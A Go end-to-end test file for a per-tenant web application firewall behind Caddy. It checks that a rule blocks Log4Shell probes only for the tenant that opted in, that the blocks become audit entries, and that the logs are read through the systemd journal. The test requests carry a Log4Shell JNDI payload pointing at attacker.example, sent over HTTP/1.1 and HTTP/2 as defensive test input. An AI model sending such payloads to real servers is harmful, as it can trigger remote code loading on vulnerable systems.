//go:build waf_real_caddy && !containarium_client

// #662 acceptance criteria 1 (ingress) and 3, from the policy API to a real
// Caddy: a tenant opts in, the route sync applies it, a CRS rule blocks a
// split Log4Shell over TLS, and only that tenant is affected. Run by
// .github/workflows/waf-caddy-e2e.yml with WAF_CADDY_BIN (the release asset).

package server

import (
	"bytes"
	"context"
	"crypto/tls"
	"errors"
	"fmt"
	"maps"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"

	"golang.org/x/net/http2"
	"golang.org/x/net/http2/hpack"

	"github.com/footprintai/containarium/internal/app"
	"github.com/footprintai/containarium/internal/audit"
	"github.com/footprintai/containarium/internal/caddytest"
	"github.com/footprintai/containarium/internal/waflog"
	"github.com/footprintai/containarium/pkg/core/incus"
	pb "github.com/footprintai/containarium/pkg/pb/containarium/v1"
)

func TestWAFRealCaddy_TenantPolicy(t *testing.T) {
	const aliceHost, bobHost = "alice.waf.test", "bob.waf.test"
	c := caddytest.Start(t, "WAF_CADDY_BIN", aliceHost, bobHost)
	ip, port, hits := caddytest.Backend(t)
	ctx := wafAdminCtx()

	records := &fakeRouteRecords{records: []*app.RouteRecord{
		{FullDomain: aliceHost, ContainerName: "alice-container", TargetIP: ip, TargetPort: port, Protocol: "http", Active: true},
		{FullDomain: bobHost, ContainerName: "bob-container", TargetIP: ip, TargetPort: port, Protocol: "http", Active: true},
	}}
	boxes := func() ([]incus.ContainerInfo, error) {
		return []incus.ContainerInfo{{Name: "alice-container"}, {Name: "bob-container"}}, nil
	}
	waf := NewWafServer(NewMemWafPolicyStore())
	waf.SetHostArmed(true)
	proxy := app.NewProxyManager(c.AdminURL, "waf.test").OfferWAF()
	source := newWafIngressSource(waf.store.Load, records, boxes, true)
	proxy.SetIngressWAFSource(source)
	waf.setIngressReporter(&wafIngressReporter{edge: wafEdgeOf(proxy), source: source})
	var audited []*audit.AuditEntry
	proxy.OnWAFDegraded(wafDegradedAudit(func(_ context.Context, e *audit.AuditEntry) error {
		audited = append(audited, e)
		return nil
	}))
	job := app.NewRouteSyncJob(nil, proxy, 0)
	job.SetRouteLister(records)

	sync := func() {
		t.Helper()
		if err := job.SyncNow(context.Background()); err != nil {
			t.Fatalf("sync: %v", err)
		}
	}
	status := func() *pb.TenantWafStatus {
		t.Helper()
		resp, err := waf.GetTenantWafStatus(ctx, &pb.GetTenantWafStatusRequest{Tenant: "alice"})
		if err != nil {
			t.Fatalf("status: %v", err)
		}
		return resp.GetStatus()
	}
	send := func(step, host string, code int, reaches bool) {
		t.Helper()
		c.Expect(t, hits, step, host, caddytest.Log4Shell(t, host), code, reaches)
	}

	// Off by default: the control, where the attack reaches the server.
	sync()
	send("no policy, alice", aliceHost, http.StatusOK, true)
	send("no policy, bob", bobHost, http.StatusOK, true)

	if _, err := waf.SetTenantWafPolicy(ctx, &pb.SetTenantWafPolicyRequest{Policy: &pb.TenantWafPolicy{
		Tenant: "alice", Mode: pb.WafMode_WAF_MODE_BLOCK, Ingress: true,
	}}); err != nil {
		t.Fatalf("set: %v", err)
	}
	if got := status().GetIngressState(); got != pb.WafPlaneState_WAF_PLANE_STATE_NOT_APPLIED {
		t.Errorf("before the sync: ingress = %s", got)
	}
	sync()
	send("alice opted in", aliceHost, http.StatusForbidden, false)
	send("bob did not", bobHost, http.StatusOK, true)
	st := status()
	if st.GetIngressState() != pb.WafPlaneState_WAF_PLANE_STATE_APPLIED || st.GetProtectedRouteCount() != 1 ||
		st.GetLastReconcileTime() == nil || len(st.GetRoutes()) != 1 || st.GetRoutes()[0].GetHost() != aliceHost {
		t.Errorf("status = %v", st)
	}
	if len(audited) != 0 {
		t.Errorf("a protected tenant raised degraded events: %v", audited)
	}

	if _, err := waf.DeleteTenantWafPolicy(ctx, &pb.DeleteTenantWafPolicyRequest{Tenant: "alice"}); err != nil {
		t.Fatalf("delete: %v", err)
	}
	sync()
	send("policy deleted", aliceHost, http.StatusOK, true)
	if got := status().GetIngressState(); got != pb.WafPlaneState_WAF_PLANE_STATE_OFF {
		t.Errorf("after delete: ingress = %s", got)
	}
}

// The release asset's own log lines become audit entries (#662 S5): a block and
// a detection, with the tenant, host and rule ids and nothing of the request.
// With WAF_JOURNAL_TEST set the same lines also go through a real systemd
// journal, which is where the daemon reads them from.
func TestWAFRealCaddy_Audit(t *testing.T) {
	const aliceHost, bobHost = "alice.waf.test", "bob.waf.test"
	c := caddytest.Start(t, "WAF_CADDY_BIN", aliceHost, bobHost)
	ip, port, hits := caddytest.Backend(t)
	ctx := wafAdminCtx()

	records := &fakeRouteRecords{records: []*app.RouteRecord{
		{FullDomain: aliceHost, ContainerName: "alice-container", TargetIP: ip, TargetPort: port, Protocol: "http", Active: true},
		{FullDomain: bobHost, ContainerName: "bob-container", TargetIP: ip, TargetPort: port, Protocol: "http", Active: true},
	}}
	boxes := func() ([]incus.ContainerInfo, error) {
		return []incus.ContainerInfo{{Name: "alice-container"}, {Name: "bob-container"}}, nil
	}
	waf := NewWafServer(NewMemWafPolicyStore())
	waf.SetHostArmed(true)
	proxy := app.NewProxyManager(c.AdminURL, "waf.test").OfferWAF()
	proxy.SetIngressWAFSource(newWafIngressSource(waf.store.Load, records, boxes, true))
	job := app.NewRouteSyncJob(nil, proxy, 0)
	job.SetRouteLister(records)
	for tenant, mode := range map[string]pb.WafMode{"alice": pb.WafMode_WAF_MODE_BLOCK, "bob": pb.WafMode_WAF_MODE_DETECT} {
		if _, err := waf.SetTenantWafPolicy(ctx, &pb.SetTenantWafPolicyRequest{Policy: &pb.TenantWafPolicy{
			Tenant: tenant, Mode: mode, Ingress: true,
		}}); err != nil {
			t.Fatalf("set %s: %v", tenant, err)
		}
	}
	if err := job.SyncNow(context.Background()); err != nil {
		t.Fatalf("sync: %v", err)
	}

	// A URI several times journald's 48 KiB line limit, in two-byte characters
	// so that a cut can fall inside one: every line of the request is cut into
	// pieces the reader leaves out (#4092), and it must still be recorded.
	longURI := []string{"GET /?q=" + strings.Repeat("é", 120<<10) + " HTTP/1.1\r\nHost: " + aliceHost +
		"\r\nUser-Agent: waf-e2e\r\nAccept: */*\r\nX-Api-Version: ${jndi:ldap://attacker.example/a}\r\nConnection: close\r\n\r\n"}
	c.Expect(t, hits, "alice, BLOCK with a long URI", aliceHost, longURI, http.StatusForbidden, false)
	c.Expect(t, hits, "alice, BLOCK", aliceHost, caddytest.Log4Shell(t, aliceHost), http.StatusForbidden, false)
	c.Expect(t, hits, "bob, DETECT", bobHost, caddytest.Log4Shell(t, bobHost), http.StatusOK, true)
	// A regular "host" field naming alice beside an authority naming bob: the
	// request is bob's, and so is its detection (#4092).
	if status := h2Log4ShellWithHostField(t, c, bobHost, aliceHost); status != http.StatusOK {
		t.Fatalf("bob over HTTP/2: status %d", status)
	}
	c.Expect(t, hits, "bob, harmless", bobHost, caddytest.Request(bobHost, "GET", "", ""), http.StatusOK, true)

	// check collects through read and expects exactly the two blocks and the
	// detection.
	check := func(t *testing.T, read func(string, time.Time) (waflog.Batch, error)) {
		t.Helper()
		var audited []*audit.AuditEntry
		collector := newWafMatchCollector(read, wafRouteTenants(proxy), nil, func(_ context.Context, e *audit.AuditEntry) error {
			audited = append(audited, e)
			return nil
		}, nil)
		collector.since = time.Now().Add(-time.Minute)
		requests := func() (n int) {
			for _, e := range audited {
				n += wafDetail(t, e).Requests
			}
			return n
		}
		for deadline := time.Now().Add(20 * time.Second); requests() < 4 && time.Now().Before(deadline); time.Sleep(200 * time.Millisecond) {
			collector.poll(context.Background())
		}
		// Another poll finds nothing new.
		collector.poll(context.Background())
		got := map[string]int{} // requests, by action, tenant and host
		for _, e := range audited {
			t.Logf("audit: %s tenant %q %s", e.Action, e.ResourceID, e.Detail)
			if strings.Contains(e.Detail, "jndi") || strings.Contains(e.Detail, "attacker") {
				t.Errorf("the entry carries request data: %s", e.Detail)
			}
			d := wafDetail(t, e)
			if !slices.Contains(d.RuleIDs, 944150) {
				t.Errorf("no rule 944150 in %s", e.Detail)
			}
			got[e.Action+" "+e.ResourceID+" "+d.Host] += d.Requests
		}
		want := map[string]int{
			"network_policy.waf_block alice " + aliceHost: 2,
			"network_policy.waf_detect bob " + bobHost:    2,
		}
		if !maps.Equal(got, want) {
			t.Errorf("requests = %v, want %v", got, want)
		}
	}

	t.Run("caddy output", func(t *testing.T) {
		read := 0
		check(t, func(string, time.Time) (waflog.Batch, error) {
			lines := strings.SplitAfter(c.Logs(), "\n")
			// The last element is a line still being written, or empty.
			complete := lines[:len(lines)-1]
			batch := waflog.Batch{Messages: complete[read:]}
			read = len(complete)
			return batch, nil
		})
	})

	t.Run("systemd journal", func(t *testing.T) {
		if os.Getenv("WAF_JOURNAL_TEST") == "" {
			t.Skip("WAF_JOURNAL_TEST is not set (needs systemd and passwordless sudo)")
		}
		unit := fmt.Sprintf("waf-journal-%d", os.Getpid())
		logFile := filepath.Join(t.TempDir(), "caddy.log")
		if err := os.WriteFile(logFile, []byte(c.Logs()), 0o600); err != nil {
			t.Fatalf("write: %v", err)
		}
		// #nosec G204 -- test-chosen unit name and temp file
		if out, err := exec.Command("sudo", "-n", "systemd-run", "--quiet", "--wait", "--unit="+unit,
			"/bin/sh", "-c", `cat "$1"; sleep 1`, "sh", logFile).CombinedOutput(); err != nil {
			t.Fatalf("systemd-run: %v: %s", err, out)
		}
		run := func(cmd []string) (string, int, error) {
			var stdout bytes.Buffer
			command := exec.Command("sudo", append([]string{"-n"}, cmd...)...) // #nosec G204 -- the journal reader's own command
			command.Stdout, command.Stderr = &stdout, os.Stderr
			err := command.Run()
			var exit *exec.ExitError
			if errors.As(err, &exit) {
				return stdout.String(), exit.ExitCode(), nil
			}
			return stdout.String(), 0, err
		}
		cuts := 0 // lines read without their middle
		counted := func(cmd []string) (string, int, error) {
			out, code, err := run(cmd)
			cuts += strings.Count(out, "\n-- cut\n")
			return out, code, err
		}
		journal := waflog.Journal{Exec: counted, Unit: unit, Limit: wafLogReadLimit}
		check(t, journal.Read)
		if cuts == 0 {
			t.Errorf("no line was read without its middle: the long URI tests nothing here")
		}

		// Cut off at the limit, then resumed: nothing is lost or repeated.
		since := time.Now().Add(-5 * time.Minute)
		all, err := journal.Read("", since)
		if err != nil || len(all.Messages) < 4 || all.More {
			t.Fatalf("whole read = %d messages, more %v, %v", len(all.Messages), all.More, err)
		}
		small := waflog.Journal{Exec: run, Unit: unit, Limit: 2}
		var paged []string
		cursor := ""
		for range 100 {
			b, err := small.Read(cursor, since)
			if err != nil {
				t.Fatalf("paged read: %v", err)
			}
			paged, cursor = append(paged, b.Messages...), b.Cursor
			if !b.More {
				break
			}
		}
		if !slices.Equal(paged, all.Messages) {
			t.Errorf("paged read gave %d messages, whole read %d", len(paged), len(all.Messages))
		}
		if again, err := journal.Read(cursor, since); err != nil || len(again.Messages) != 0 {
			t.Errorf("after the end: %d messages, %v", len(again.Messages), err)
		}
	})
}

// h2Log4ShellWithHostField sends a Log4Shell probe over HTTP/2 to authority,
// with a regular "host" field naming other, which Go's client never sends.
func h2Log4ShellWithHostField(t *testing.T, c *caddytest.Caddy, authority, other string) int {
	t.Helper()
	// The certificate comes from the Caddy under test's own throwaway CA.
	conn, err := tls.Dial("tcp", c.TLSAddr, &tls.Config{ServerName: authority, NextProtos: []string{"h2"}, InsecureSkipVerify: true}) // #nosec G402 -- test client for a throwaway local CA
	if err != nil {
		t.Fatalf("dial: %v", err)
	}
	defer func() { _ = conn.Close() }()
	_ = conn.SetDeadline(time.Now().Add(20 * time.Second))
	if _, err := conn.Write([]byte(http2.ClientPreface)); err != nil {
		t.Fatalf("preface: %v", err)
	}
	framer := http2.NewFramer(conn, conn)
	framer.ReadMetaHeaders = hpack.NewDecoder(4096, nil)
	if err := framer.WriteSettings(); err != nil {
		t.Fatalf("settings: %v", err)
	}
	var block bytes.Buffer
	encoder := hpack.NewEncoder(&block)
	for _, f := range []hpack.HeaderField{
		{Name: ":method", Value: "GET"}, {Name: ":scheme", Value: "https"},
		{Name: ":authority", Value: authority}, {Name: ":path", Value: "/"},
		{Name: "host", Value: other},
		{Name: "user-agent", Value: "waf-e2e"}, {Name: "accept", Value: "*/*"},
		{Name: "x-api-version", Value: "${jndi:ldap://attacker.example/a}"},
	} {
		if err := encoder.WriteField(f); err != nil {
			t.Fatalf("encode: %v", err)
		}
	}
	if err := framer.WriteHeaders(http2.HeadersFrameParam{StreamID: 1, BlockFragment: block.Bytes(), EndStream: true, EndHeaders: true}); err != nil {
		t.Fatalf("headers: %v", err)
	}
	for {
		frame, err := framer.ReadFrame()
		if err != nil {
			t.Fatalf("read: %v", err)
		}
		switch f := frame.(type) {
		case *http2.MetaHeadersFrame:
			status, err := strconv.Atoi(f.PseudoValue("status"))
			if err != nil {
				t.Fatalf("status: %v", err)
			}
			return status
		case *http2.RSTStreamFrame:
			t.Fatalf("the server reset the stream: %v", f.ErrCode)
		}
	}
}
